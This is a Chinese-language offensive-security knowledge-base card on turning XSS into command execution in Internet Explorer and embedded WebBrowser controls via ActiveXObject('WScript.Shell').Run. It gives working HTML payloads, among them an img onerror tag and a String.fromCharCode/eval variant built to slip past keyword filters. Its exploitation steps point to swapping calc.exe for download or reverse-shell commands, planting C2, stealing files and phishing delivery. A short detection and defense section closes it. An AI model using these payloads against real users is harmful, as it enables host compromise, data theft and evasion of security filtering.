---
id: web-generic-xss-ie-activex-wscript-shell-command-execution
title: IE/嵌入 WebBrowser 下的 XSS to RCE：ActiveXObject('WScript.Shell').Run 执行系统命令，String.fromCharCode 变形规避关键字
type: scenario
domain: web
path: web/generic/xss
technique: xss-ie-activex-wscript-shell-rce
tags:
- xss
- ie
- activex
- wscript-shell
- rce
- client-side
- legacy
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V909
  verified_at: '2026-11-17T15:36:13+08:00'
  notes: 已对照 9105 原文核对：WScript.Shell（wshom.ocx）ActiveX 执行系统命令、var shell=new ActiveXObject("WScript.Shell"); shell.run("calc.exe")、String.fromCharCode 数字串（解码为 var o=new ActiveXObject('WScript.Shell'); o.Run('calc.exe');）与原文一致；Node Buffer base64 变形来自原文 XMind 章节，引用无误。卡内 <img onerror=ActiveXObject...> 为按原文能力组合的等价 PoC（原文未给该确切标签形态）。ActiveX 启用前提与现代失效边界已写明，confidence medium 合理。dedup：与 Electron nodeIntegration 卡（现代 Node 面）、HTA ActiveX 投递卡（mshta 载体）非同一链；dup-scan 无 pair。原文无版本区间，affected_versions 未设。未复现。
url: /docs/web/generic/xss/web-generic-xss-ie-activex-wscript-shell-command-execution/
draft: false
kb_aliases:
- XSS to RCE
- ActiveXObject WScript.Shell
- IE XSS 命令执行
- String.fromCharCode XSS
- WScript.Shell Run
---

## 一句话结论

当受害者使用 IE（或嵌入 IE WebBrowser 控件的客户端）且允许页面创建 ActiveX 控件时，一个普通 XSS 即可升级为命令执行：`new ActiveXObject("WScript.Shell").Run("calc.exe")` 直接启动系统进程；把脚本用 `String.fromCharCode(...)` 还原后交给 `eval`，还能让请求/页面中不出现 `WScript`、`Run`、`calc` 等关键字，规避只做字符串匹配的检测。

## 原理

- **ActiveX 是 IE 的脚本能力面**：IE 在安全设置允许（“对未标记为可安全执行脚本的 ActiveX 控件初始化并执行脚本”启用）时，页面 JavaScript 可以 `new ActiveXObject(progid)` 实例化本机 COM 组件。`WScript.Shell`（wshom.ocx）是 Windows Script Host 提供的组件，暴露 `Run`、`Exec`、`RegRead/RegWrite`、`Environment` 等能力。
- **XSS 提供执行上下文**：攻击者通过反射/存储型 XSS 在目标站点（或内嵌浏览器控件打开的页面）执行任意 JS；脚本以当前用户身份调用 `WScript.Shell.Run("cmd.exe /c ...")`，即完成从 Web 漏洞到主机命令执行的升级。
- **字符串变形**：`eval(String.fromCharCode(...))` 把 Base10 ASCII 序列在运行时还原为恶意代码，页面源码、请求参数与 WAF 日志中不存在 `WScript`、`ActiveXObject`、`calc` 等敏感字符串，绕过关键字黑名单；原文还给出 `new Buffer(base64,'base64').toString()` 的 Node 侧同类变形。
- **限制**：只有 IE/WebBrowser 控件环境存在 `ActiveXObject`；Chrome/Firefox/Edge Chromium 中 `ActiveXObject` 未定义，脚本直接报错。ActiveX 是否可实例化取决于 IE 安全区域与“初始化并执行未标记安全的 ActiveX 控件”设置，现代 Windows/IE 默认更严格。

## 触发条件

- 目标用户使用 IE 或内嵌 IE WebBrowser 控件的桌面客户端访问存在 XSS 的页面；
- IE 安全设置允许创建 ActiveX 控件（内网/兼容性站点常见）；
- XSS 可执行任意 JS（无严格 CSP，或 CSP 不适用）；
- 攻击者能让受害者访问恶意页面/链接或被存储型 XSS 触发。

## 利用步骤

1. 确认 XSS 可执行 JS，并探测是否 IE 环境（如 `try { new ActiveXObject("WScript.Shell") } catch(e) {}`）。
2. 直接执行验证：`<img src=x onerror="new ActiveXObject('WScript.Shell').Run('calc.exe')">`。
3. 若需绕过关键字检测，用 `String.fromCharCode` 生成整段代码并 `eval`，或 base64 + `Buffer`/`atob` 变形。
4. 将 `calc.exe` 替换为下载/反弹命令（`cmd.exe /c powershell ...`），进一步落地 C2 或窃取文件。
5. 结合钓鱼/水坑投递页面，等待受害者触发。

## PoC

```html
<img src=x onerror="new ActiveXObject('WScript.Shell').Run('calc.exe')">
```

`String.fromCharCode` 变形（原文示例，解码后为 `var o=new ActiveXObject('WScript.Shell'); o.Run('calc.exe');`）：

```html
<img src=x onerror="eval(String.fromCharCode(10,118,97,114,32,111,61,110,101,119,32,65,99,116,105,118,101,88,79,98,106,101,99,116,40,39,87,83,99,114,105,112,116,46,115,104,101,108,108,39,41,59,10,111,46,114,117,110,40,39,99,97,108,99,46,101,120,101,39,41,59,10));">
```

## 变体与关联

- 变体：`WScript.Shell.Exec` 获取命令输出；配合 `ActiveXObject("Microsoft.XMLHTTP")` 或 ADODB.Stream 读写文件。
- 变体：Node/Electron 环境中同类 XSS to RCE 用 `require('child_process').exec`，见关联卡；XMind 2020 等桌面客户端即此类。
- 关联：[[web-generic-xss-electron-nodeintegration-renderer-rce]]——Electron nodeIntegration 下 XSS 直接 require child_process 的现代等价形态。
- 关联：[[pentest-initial-access-hta-activex-download-exec-chain]]——HTA 环境用 ActiveX 下载执行的投递链，机制同源但载体不同。
- 边界：非 IE 浏览器、ActiveX 被禁用/提示拦截、Windows 高版本默认限制时失效；现代环境更多转向 Electron/内嵌 WebView 的 Node/桥接接口。

## 检测与防御

- 检测：页面/请求中出现 `ActiveXObject`、`WScript.Shell`、`String.fromCharCode(` 长数字序列、`eval(` 包裹的编码串；浏览器进程异常创建 cmd/powershell/calc 子进程。
- 防御：淘汰 IE 与 WebBrowser 控件，或禁用“初始化并执行未标记安全的 ActiveX 控件”；对 XSS 做上下文输出编码与 CSP；终端 EDR 监控浏览器/客户端进程创建链（iexplore → cmd/powershell）。
